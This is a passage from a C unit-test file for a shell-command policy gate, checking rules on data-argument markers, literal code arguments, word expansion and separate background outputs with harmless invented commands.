    CHECK(sg_gate_evaluate(gate, split, sizeof(split) - 1, buffer, size,
                           &result) == SG_OK);
    CHECK(result.effect.status == SG_EFFECT_NO_MATCH);
    CHECK(sg_gate_evaluate(gate, composed, sizeof(composed) - 1, buffer, size,
                           &result) == SG_OK);
    CHECK(result.effect.status == SG_EFFECT_NO_MATCH);
    fields.argv = "6:unpack,18:--output=elsewhere,";
    CHECK(sg_gate_evaluate(gate, split, sizeof(split) - 1, buffer, size,
                           &result) == SG_OK);
    CHECK(result.effect.status == SG_EFFECT_MATCH);
    CHECK(result.effect.rule_id == rule.id &&
          result.verdict == SG_VERDICT_DENY);
    fields.argv = NULL;
    CHECK(sg_gate_evaluate(gate, erased, sizeof(erased) - 1, buffer, size,
                           &result) == SG_OK);
    CHECK(result.effect.status == SG_EFFECT_MATCH);
    CHECK(result.effect.rule_id == rule.id);
  }
  CHECK(fields.calls == 8);

  free(buffer);
  sg_gate_free(gate);
  st_policy_free(shape);
}

static void test_declared_data_tail(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("collect_items * *");
  add_command_pattern(commands, "collect_items *");
  add_command_pattern(commands, "collect_items * * *");
  add_command_pattern(commands, "false");
  st_policy_t *owner = command_policy("collect_items * *");
  add_command_pattern(owner, "collect_items *");
  add_command_pattern(owner, "collect_items * * *");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_operand_model_t model = {
      .shape_policy = owner,
      .command = OPERAND_TEXT("collect_items"),
      .argument = 2,
  };
  sg_effect_rule_t rule = {
      .id = 7313,
      .action = SG_EFFECT_REQUIRE,
      .outcome = SG_VERDICT_DENY,
      .first = {.kind = SG_EFFECT_COMMAND_ARG_TAIL_IS_DATA,
                .argument_marker = "--",
                .argument_marker_length = 2,
                .owner_policy = owner,
                .operand_model = &model},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "collect_items -- -literal --data", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "collect_items -- ''", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "collect_items --mode -- -literal", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 7313);
  check(gate, "collect_items --", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 7313);
  check(gate, "collect_items -- \"$payload\"", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 7313);
  check(gate, "false && collect_items --mode input", SG_EFFECT_NO_MATCH, 0, 0);
  field_resolution_t fields = {.argv = "2:-x,2:-y,"};
  CHECK(sg_gate_set_expand_word_netargv(gate, resolve_effect_fields, &fields) ==
        SG_OK);
  const char source[] = "collect_items -- $fields";
  size_t size = sg_gate_evaluate_size_hint(sizeof source - 1);
  char *buffer = malloc(size);
  CHECK(buffer);
  CHECK(sg_gate_evaluate(gate, source, sizeof source - 1, buffer, size,
                         &result) == SG_OK);
  CHECK(result.effect.status == SG_EFFECT_NO_MATCH && fields.calls == 1);
  free(buffer);
  model.from_end = true;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  sg_gate_free(gate);
  st_policy_free(owner);
  st_policy_free(commands);
}

static void test_declared_data_argument(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate);
  CHECK(sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("record_value * *");
  add_command_pattern(commands, "record_value *");
  add_command_pattern(commands, "record_value * * *");
  add_command_pattern(commands, "command record_value * *");
  add_command_pattern(commands, "exit 0");
  add_command_pattern(commands, "probe");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *owner = command_policy("record_value * *");
  add_command_pattern(owner, "record_value *");
  add_command_pattern(owner, "record_value * * *");
  st_policy_t *shape = command_policy("record_value * *");
  sg_effect_operand_model_t model = {
      .shape_policy = shape,
      .command = OPERAND_TEXT("record_value"),
      .argument = 2,
  };
  sg_effect_rule_t rule = {
      .id = 830,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE,
      .first = {.kind = SG_EFFECT_COMMAND_ARG_IS_DATA,
                .argument_marker = "--",
                .argument_marker_length = 2,
                .owner_policy = owner,
                .operand_model = &model},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "record_value -- -data", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "record_value -- '-data with space'", SG_EFFECT_NO_MATCH, 0, 0);
  sg_effect_result_t wrong = check(gate, "record_value -q -data",
                                   SG_EFFECT_MATCH, SG_VERDICT_DENY, 830);
  CHECK(graph.nodes[wrong.first_owner].cmd.token_count == 3);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 830);
  check(gate, "record_value -data --", SG_EFFECT_MATCH, SG_VERDICT_DENY, 830);
  check(gate, "record_value --lookalike -data", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 830);
  check(gate, "record_value $'\x2d\x2d' '-data'", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "record_value --", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 830);
  check(gate, "record_value \"$guard\" -data", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 830);
  check(gate, "record_value -- \"$value\"", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY,
        830);
  check(gate, "command record_value -- -data", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 830);
  check(gate, "probe", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "exit 0; record_value -q -data", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "probe && record_value -q -data", SG_EFFECT_MATCH,
        SG_VERDICT_DENY, 830);
  check(gate, "probe || record_value -- -data", SG_EFFECT_NO_MATCH, 0, 0);
  st_policy_t *tail_shape = command_policy("record_value * * *");
  model.shape_policy = tail_shape;
  model.from_end = true;
  model.argument = 0;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "record_value tag -- -data", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "record_value -- tag -data", SG_EFFECT_MATCH, SG_VERDICT_DENY,
        830);
  check(gate, "record_value tag -data --", SG_EFFECT_MATCH, SG_VERDICT_DENY,
        830);
  st_policy_t *attached = command_policy("record_value *");
  model.shape_policy = attached;
  model.from_end = false;
  model.argument = 1;
  model.operand_prefix = (sg_effect_operand_bytes_t)OPERAND_TEXT("--value=");
  rule.first.argument_marker = NULL;
  rule.first.argument_marker_length = 0;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "record_value --value=-data", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "record_value --value=", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "record_value --value", SG_EFFECT_MATCH, SG_VERDICT_DENY, 830);
  check(gate, "record_value --other=-data", SG_EFFECT_MATCH, SG_VERDICT_DENY,
        830);
  rule.first.argument_marker = "--";
  rule.first.argument_marker_length = 2;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  rule.first.argument_marker = NULL;
  rule.first.argument_marker_length = 0;
  rule.action = SG_EFFECT_DENY_IF;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  rule.action = SG_EFFECT_REQUIRE;
  model.operand_prefix = (sg_effect_operand_bytes_t){0};
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  static const char broken_marker[] = {'-', 0, '-'};
  rule.first.argument_marker = broken_marker;
  rule.first.argument_marker_length = sizeof broken_marker;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);
  check(gate, "record_value --value=-data", SG_EFFECT_NO_MATCH, 0, 0);
  rule.first.argument_marker = "record_value";
  rule.first.argument_marker_length = sizeof("record_value") - 1;
  model.from_end = true;
  model.argument = 0;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "record_value -data", SG_EFFECT_MATCH, SG_VERDICT_DENY, 830);
  char owned_marker[] = "--";
  rule.first.argument_marker = owned_marker;
  rule.first.argument_marker_length = 2;
  model.shape_policy = shape;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  owned_marker[0] = '!';
  check(gate, "record_value -- -data", SG_EFFECT_NO_MATCH, 0, 0);
  rule.first.argument_marker = "--";
  sg_effect_rule_t batch[] = {rule, rule, rule};
  batch[0].id = 831;
  batch[1].id = 832;
  batch[2].id = 833;
  batch[2].first.argument_marker = "-q";
  CHECK(sg_gate_set_effect_rules(gate, batch, 3) == SG_OK);
  check(gate, "record_value -- -data", SG_EFFECT_MATCH, SG_VERDICT_DENY, 833);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 833);
  sg_gate_free(gate);
  st_policy_free(attached);
  st_policy_free(tail_shape);
  st_policy_free(shape);
  st_policy_free(owner);
  st_policy_free(commands);
}

static void test_expanded_data_argument(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate);
  CHECK(sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *shape = command_policy("record_value * * tail");
  sg_effect_operand_model_t data = {
      .shape_policy = shape,
      .command = OPERAND_TEXT("record_value"),
      .argument = 2,
  };
  sg_effect_rule_t rule = {
      .id = 838,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE,
      .first = {.kind = SG_EFFECT_COMMAND_ARG_IS_DATA,
                .argument_marker = "--",
                .argument_marker_length = 2,
                .owner_policy = shape,
                .operand_model = &data},
  };
  const char source[] = "record_value $fields tail";
  size_t size = sg_gate_evaluate_size_hint(128);
  char *buffer = malloc(size);
  CHECK(buffer);
  field_resolution_t fields = {.argv = "2:--,5:-data,"};
  CHECK(sg_gate_set_expand_word_netargv(gate, resolve_effect_fields, &fields) ==
        SG_OK);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  CHECK(sg_gate_evaluate(gate, source, sizeof source - 1u, buffer, size,
                         &result) == SG_OK);
  CHECK(result.effect.status == SG_EFFECT_NO_MATCH);
  fields.argv = "5:-data,2:--,";
  CHECK(sg_gate_evaluate(gate, source, sizeof source - 1u, buffer, size,
                         &result) == SG_OK);
  CHECK(result.effect.status == SG_EFFECT_MATCH &&
        result.effect.rule_id == 838);
  sg_effect_operand_model_t tail = {
      .shape_policy = shape,
      .command = OPERAND_TEXT("record_value"),
      .argument = 0,
      .from_end = true,
  };
  sg_effect_rule_t batch[] = {
      {.id = 837,
       .outcome = SG_VERDICT_DENY,
       .action = SG_EFFECT_REQUIRE,
       .first = {.kind = SG_EFFECT_COMMAND_FILE_IS,
                 .path = "/project/tail",
                 .path_length = sizeof("/project/tail") - 1,
                 .owner_policy = shape,
                 .operand_model = &tail}},
      rule,
  };
  CHECK(sg_gate_set_effect_rules(gate, batch, 2) == SG_OK);
  fields.argv = "2:--,5:-data,";
  CHECK(sg_gate_evaluate(gate, source, sizeof source - 1u, buffer, size,
                         &result) == SG_OK);
  CHECK(result.effect.status == SG_EFFECT_NO_MATCH);
  fields.argv = "5:-data,2:--,";
  CHECK(sg_gate_evaluate(gate, source, sizeof source - 1u, buffer, size,
                         &result) == SG_OK);
  CHECK(result.effect.status == SG_EFFECT_MATCH &&
        result.effect.rule_id == 838);
  const char erased[] = "record_value -- $fields -data tail";
  fields.argv = NULL;
  CHECK(sg_gate_evaluate(gate, erased, sizeof erased - 1u, buffer, size,
                         &result) == SG_OK);
  CHECK(result.effect.status == SG_EFFECT_NO_MATCH);

  const char split_marker[] = "record_value $fields -data tail";
  st_policy_t *long_shape = command_policy("record_value * * * tail");
  tail.shape_policy = data.shape_policy = long_shape;
  batch[0].first.owner_policy = batch[1].first.owner_policy = long_shape;
  data.from_end = true;
  data.argument = 1;
  CHECK(sg_gate_set_effect_rules(gate, batch, 2) == SG_OK);
  fields.argv = "3:tag,2:--,";
  CHECK(sg_gate_evaluate(gate, split_marker, sizeof split_marker - 1u, buffer,
                         size, &result) == SG_OK);
  CHECK(result.effect.status == SG_EFFECT_NO_MATCH);
  fields.argv = "2:--,3:tag,";
  CHECK(sg_gate_evaluate(gate, split_marker, sizeof split_marker - 1u, buffer,
                         size, &result) == SG_OK);
  CHECK(result.effect.status == SG_EFFECT_MATCH &&
        result.effect.rule_id == 838);
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  CHECK(shell_dep_graph_parse(split_marker, sizeof split_marker - 1u,
                              "/project", NULL, &graph) == SHELL_DEP_OK);
  sg_effect_result_t retained;
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &retained) ==
        SG_OK);
  CHECK(retained.status == SG_EFFECT_UNKNOWN && retained.rule_id == 838);
  free(buffer);
  sg_gate_free(gate);
  st_policy_free(long_shape);
  st_policy_free(shape);
}

typedef struct {
  const char *fields;
  unsigned calls;
  bool unresolved;
  bool use_later;
  const char *later_fields;
} glob_fields_fixture_t;

static shell_expand_status_t
resolve_fixture_glob(const shell_expand_word_request_t *request,
                     const char **argv, size_t *len, void *user) {
  glob_fields_fixture_t *fixture = user;
  if (request->purpose != SHELL_EXPAND_WORD_ARGUMENT ||
      request->word_length != sizeof("./*.fixture") - 1u ||
      memcmp(request->source + request->word_offset, "./*.fixture",
             sizeof("./*.fixture") - 1u))
    return SHELL_EXPAND_UNRESOLVED;
  ++fixture->calls;
  if (fixture->unresolved)
    return SHELL_EXPAND_UNRESOLVED;
  *argv = fixture->use_later && request->owner_offset ? fixture->later_fields
                                                      : fixture->fields;
  *len = *argv ? strlen(*argv) : 0;
  return SHELL_EXPAND_RESOLVED;
}

static void check_source_fields(sg_gate_t *gate, const char *source,
                                char *buffer, size_t bytes,
                                sg_effect_status_t expected, uint64_t id) {
  CHECK(sg_gate_evaluate(gate, source, strlen(source), buffer, bytes,
                         &result) == SG_OK);
  if (result.effect.status != expected)
    fprintf(stderr, "field proof on %s: got %d expected %d; verdict %d\n",
            source, result.effect.status, expected, result.verdict);
  CHECK(result.effect.status == expected);
  if (expected != SG_EFFECT_NO_MATCH) {
    CHECK(result.effect.rule_id == id &&
          result.effect.verdict == SG_VERDICT_DENY);
    CHECK(sg_result_deciding_policy(&result).effect_rule_id == id);
  }
}

static void test_declared_code_literal_origin(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("render_fragment * *");
  add_command_pattern(commands, "render_fragment * * * *");
  add_command_pattern(commands, "command render_fragment * *");
  add_command_pattern(commands, "bash -c *");
  add_command_pattern(commands, "observe_fragment *");
  add_command_pattern(commands, "false");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *owner = command_policy("render_fragment * *");
  st_policy_t *shape = command_policy("render_fragment --code *");
  sg_effect_operand_model_t model = {
      .shape_policy = shape,
      .command = OPERAND_TEXT("render_fragment"),
      .argument = 2,
  };
  sg_effect_rule_t rule = {
      .id = 4846,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE,
      .first = {.kind = SG_EFFECT_COMMAND_ARG_SOURCE_LITERAL,
                .owner_policy = owner,
                .operand_model = &model},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "render_fragment --code 'say hi'", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "render_fragment --code say\\ hi", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "render_fragment --code 'literal $word'", SG_EFFECT_NO_MATCH, 0,
        0);
  check(gate, "render_fragment --code ''", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "render_fragment --code \"$program\"", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 4846);
  check(gate, "program='say hi'; render_fragment --code \"$program\"",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4846);
  check(gate, "render_fragment --data 'say hi'", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 4846);
  check(gate, "command render_fragment --code 'say hi'", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 4846);
  check(gate, "false && render_fragment --code \"$program\"",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "observe_fragment \"$program\"", SG_EFFECT_NO_MATCH, 0, 0);

  sg_effect_rule_t invalid = rule;
  invalid.action = SG_EFFECT_DENY_IF;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.first.argument_marker = "--";
  invalid.first.argument_marker_length = 2;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  check(gate, "render_fragment --code \"$program\"", SG_EFFECT_UNKNOWN,
        SG_VERDICT_DENY, 4846);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 4846);

  st_policy_t *bash = command_policy("bash -c *");
  sg_effect_operand_model_t code = {
      .shape_policy = bash, .command = OPERAND_TEXT("bash"), .argument = 2};
  sg_effect_rule_t bash_rule = rule;
  bash_rule.first.owner_policy = bash;
  bash_rule.first.operand_model = &code;
  CHECK(sg_gate_set_effect_rules(gate, &bash_rule, 1) == SG_OK);
  check(gate, "bash -c 'printf safe'", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "bash -c \"$program\"", SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4846);
  sg_gate_free(gate);
  st_policy_free(bash);
  st_policy_free(shape);
  st_policy_free(owner);
  st_policy_free(commands);
}

static void test_expanded_code_literal_origin(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *shape = command_policy("render_fragment label --code * tail");
  sg_effect_operand_model_t model = {
      .shape_policy = shape,
      .command = OPERAND_TEXT("render_fragment"),
      .argument = 3,
  };
  sg_effect_rule_t rule = {
      .id = 4846,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE,
      .first = {.kind = SG_EFFECT_COMMAND_ARG_SOURCE_LITERAL,
                .owner_policy = shape,
                .operand_model = &model},
  };
  sg_effect_rule_t rows[] = {rule, rule};
  rows[0].id = 4845;
  rows[0].action = SG_EFFECT_DENY_IF;
  rows[0].first.kind = SG_EFFECT_COMMAND_FILE_OPERAND;
  rows[0].first.path = "/project/missing";
  rows[0].first.path_length = sizeof("/project/missing") - 1u;
  field_resolution_t fields = {.argv = "5:label,6:--code,"};
  CHECK(sg_gate_set_expand_word_netargv(gate, resolve_effect_fields, &fields) ==
        SG_OK);
  const char literal[] = "render_fragment $fields 'say hi' tail";
  const char replacement[] = "render_fragment label $fields tail";
  const char erased[] = "render_fragment label --code $fields 'say hi' tail";
  size_t size = sg_gate_evaluate_size_hint(128);
  char *buffer = malloc(size);
  CHECK(buffer);
  for (unsigned tail = 0; tail < 2; ++tail) {
    model.from_end = tail != 0;
    model.argument = tail ? 1 : 3;
    CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
    for (unsigned warm = 0; warm < 2; ++warm) {
      if (warm)
        CHECK(sg_gate_set_effect_rules(gate, rows, 2) == SG_OK);
      fields.argv = "5:label,6:--code,";
      check_source_fields(gate, literal, buffer, size, SG_EFFECT_NO_MATCH, 0);
      fields.argv = "6:--code,6:say hi,";
      check_source_fields(gate, replacement, buffer, size, SG_EFFECT_UNKNOWN,
                          4846);
      fields.argv = NULL;
      check_source_fields(gate, erased, buffer, size, SG_EFFECT_NO_MATCH, 0);
    }
  }
  CHECK(shell_dep_graph_parse(replacement, sizeof replacement - 1u, "/project",
                              NULL, &graph) == SHELL_DEP_OK);
  sg_effect_result_t retained;
  CHECK(sg_gate_evaluate_effects(gate, &graph, SHELL_DEP_OK, &retained) ==
        SG_OK);
  CHECK(retained.status == SG_EFFECT_UNKNOWN && retained.rule_id == 4846);
  free(buffer);
  sg_gate_free(gate);
  st_policy_free(shape);
}

/* A caller supplies exact fields only; these fixtures are inert and no
 * variable values come from the process environment. */
static shell_expand_status_t
resolve_origin_fixture(const shell_expand_word_request_t *request,
                       const char **argv, size_t *length, void *context) {
  CHECK(request->purpose == SHELL_EXPAND_WORD_ARGUMENT);
  (void)context;
  const char *word = request->source + request->word_offset;
  size_t n = request->word_length;
  *argv = "7:fixture,";
  if (n == sizeof("\"x$PRIVATE_LABEL\"") - 1u &&
      !memcmp(word, "\"x$PRIVATE_LABEL\"", n))
    *argv = "8:xfixture,";
  if (n == sizeof("\"prefix:${PRIVATE_LABEL}\"") - 1u &&
      !memcmp(word, "\"prefix:${PRIVATE_LABEL}\"", n))
    *argv = "14:prefix:fixture,";
  if (n == sizeof("literal\"$PRIVATE_LABEL\"tail") - 1u &&
      !memcmp(word, "literal\"$PRIVATE_LABEL\"tail", n))
    *argv = "18:literalfixturetail,";
  if (n == sizeof("--message=\"${PRIVATE_LABEL}\"") - 1u &&
      !memcmp(word, "--message=\"${PRIVATE_LABEL}\"", n))
    *argv = "17:--message=fixture,";
  if (n == sizeof("$ERASE") - 1u && !memcmp(word, "$ERASE", n))
    *argv = "";
  if (n == sizeof("$PAIR") - 1u && !memcmp(word, "$PAIR", n))
    *argv = "4:left,5:right,";
  *length = strlen(*argv);
  return SHELL_EXPAND_RESOLVED;
}

static void test_disjoint_background_output_operands(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *commands = command_policy("build_fixture * *");
  add_command_pattern(commands, "probe");
  add_command_pattern(commands, "other_fixture * *");
  CHECK(sg_gate_add_policy_borrowed(gate, commands, SG_VERDICT_ALLOW) == SG_OK);
  st_policy_t *shape = command_policy("build_fixture --output *");
  sg_effect_operand_model_t model = {
      .shape_policy = shape,
      .command = OPERAND_TEXT("build_fixture"),
      .argument = 2,
  };
  sg_effect_rule_t rule = {
      .id = 4852,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE_DISJOINT_BACKGROUND_OUTPUTS,
      .first = {.kind = SG_EFFECT_COMMAND_FILE_OPERAND,
                .owner_policy = shape,
                .operand_model = &model},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "build_fixture --output a & build_fixture --output b &",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "build_fixture --output a & build_fixture --output a",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "build_fixture --output a & other_fixture --output a &",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "build_fixture --output \"$target\" &", SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "build_fixture --output \"$target\" & build_fixture --output a &",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4852);
  check(gate, "build_fixture --output a & build_fixture --output sub/../b &",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4852);
  sg_effect_result_t pair =
      check(gate, "build_fixture --output a & build_fixture --output ./a &",
            SG_EFFECT_MATCH, SG_VERDICT_DENY, 4852);
  CHECK(pair.first_owner != pair.second_owner &&
        pair.first_edge == UINT32_MAX && pair.second_edge == UINT32_MAX);
  CHECK(graph.nodes[pair.first_owner].cmd.backgrounded &&
        graph.nodes[pair.second_owner].cmd.backgrounded);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 4852);
  check(gate,
        "build_fixture --output \"$target\" & build_fixture --output a & "
        "build_fixture --output /project/a &",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 4852);
  check(gate,
        "if probe; then build_fixture --output a & "
        "else build_fixture --output a & fi",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 4852);

  sg_effect_rule_t invalid = rule;
  invalid.join = SG_EFFECT_JOIN_FILE;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.first.path = "/project/a";
  invalid.first.path_length = sizeof("/project/a") - 1u;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  check(gate, "build_fixture --output a & build_fixture --output a &",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 4852);
  sg_gate_free(gate);
  st_policy_free(shape);
  st_policy_free(commands);
}

static void test_disjoint_background_output_sets(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *owner = command_policy("assemble_fixture --");
  add_command_pattern(owner, "assemble_fixture * *");
  add_command_pattern(owner, "assemble_fixture * * *");
  st_policy_t *shape = command_policy("assemble_fixture --");
  add_command_pattern(shape, "assemble_fixture -- *");
  add_command_pattern(shape, "assemble_fixture -- * *");
  CHECK(sg_gate_add_policy_borrowed(gate, owner, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_operand_model_t model = {
      .shape_policy = shape,
      .command = OPERAND_TEXT("assemble_fixture"),
      .argument = 2,
  };
  sg_effect_rule_t rule = {
      .id = 4878,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE_DISJOINT_BACKGROUND_OUTPUTS,
      .first = {.kind = SG_EFFECT_COMMAND_FILE_TAIL,
                .owner_policy = owner,
                .operand_model = &model},
  };
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_OK);
  check(gate, "assemble_fixture -- a b & assemble_fixture -- c d &",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "assemble_fixture -- a ./a & assemble_fixture -- b b &",
        SG_EFFECT_NO_MATCH, 0, 0);
  check(gate, "assemble_fixture -- a b & assemble_fixture -- c ./b",
        SG_EFFECT_NO_MATCH, 0, 0);
  sg_effect_result_t pair =
      check(gate, "assemble_fixture -- a b & assemble_fixture -- c ./b &",
            SG_EFFECT_MATCH, SG_VERDICT_DENY, 4878);
  CHECK(pair.first_owner != pair.second_owner &&
        graph.nodes[pair.first_owner].cmd.backgrounded &&
        graph.nodes[pair.second_owner].cmd.backgrounded);
  CHECK(sg_result_deciding_policy(&result).effect_rule_id == 4878);
  check(gate, "assemble_fixture -- & assemble_fixture -- c &",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4878);
  check(gate, "assemble_fixture -- a & assemble_fixture --config b &",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4878);
  check(gate, "assemble_fixture -- '' a & assemble_fixture -- c &",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4878);
  check(gate, "assemble_fixture -- '' a & assemble_fixture -- c a &",
        SG_EFFECT_MATCH, SG_VERDICT_DENY, 4878);
  check(gate, "assemble_fixture -- sub/../b a & assemble_fixture -- c d &",
        SG_EFFECT_UNKNOWN, SG_VERDICT_DENY, 4878);
  check(gate, "assemble_fixture -- &", SG_EFFECT_NO_MATCH, 0, 0);

  sg_effect_rule_t invalid = rule;
  invalid.action = SG_EFFECT_REQUIRE;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  invalid = rule;
  invalid.first.path = "/project";
  invalid.first.path_length = sizeof("/project") - 1u;
  CHECK(sg_gate_set_effect_rules(gate, &invalid, 1) == SG_ERR_INVALID);
  model.from_end = true;
  CHECK(sg_gate_set_effect_rules(gate, &rule, 1) == SG_ERR_INVALID);

  field_resolution_t fields = {.argv = "1:a,1:b,"};
  CHECK(sg_gate_set_expand_word_netargv(gate, resolve_effect_fields, &fields) ==
        SG_OK);
  size_t bytes = sg_gate_evaluate_size_hint(128);
  char *buffer = malloc(bytes);
  CHECK(buffer);
  const char expanded[] =
      "assemble_fixture -- $fields & assemble_fixture -- c ./b &";
  check_source_fields(gate, expanded, buffer, bytes, SG_EFFECT_MATCH, 4878);
  fields.argv = "1:a,1:d,";
  check_source_fields(gate, expanded, buffer, bytes, SG_EFFECT_NO_MATCH, 0);
  fields.argv = "0:,1:d,";
  check_source_fields(gate, expanded, buffer, bytes, SG_EFFECT_UNKNOWN, 4878);
  fields.argv = "";
  check_source_fields(gate, expanded, buffer, bytes, SG_EFFECT_UNKNOWN, 4878);
  free(buffer);

  sg_gate_free(gate);
  st_policy_free(shape);
  st_policy_free(owner);
}

static void test_disjoint_captured_background_outputs(void) {
  sg_gate_t *gate = sg_gate_new();
  CHECK(gate && sg_gate_set_cwd(gate, "/project") == SG_OK);
  CHECK(sg_gate_set_suggestions(gate, false) == SG_OK);
  st_policy_t *shape = command_policy("assemble_capture -- * *");
  CHECK(sg_gate_add_policy_borrowed(gate, shape, SG_VERDICT_ALLOW) == SG_OK);
  sg_effect_operand_model_t model = {
      .shape_policy = shape,
      .command = OPERAND_TEXT("assemble_capture"),
      .argument = 2,
  };
  sg_effect_rule_t captured = {
      .id = 4887,
      .outcome = SG_VERDICT_DENY,
      .action = SG_EFFECT_REQUIRE_DISJOINT_BACKGROUND_OUTPUTS_CAPTURED,
      .first = {.kind = SG_EFFECT_COMMAND_FILE_TAIL,
                .owner_policy = shape,
                .operand_model = &model},
  };
  sg_effect_rule_t legacy = captured;
  legacy.id = 4888;
  legacy.action = SG_EFFECT_REQUIRE_DISJOINT_BACKGROUND_OUTPUTS;
  const char separate[] =
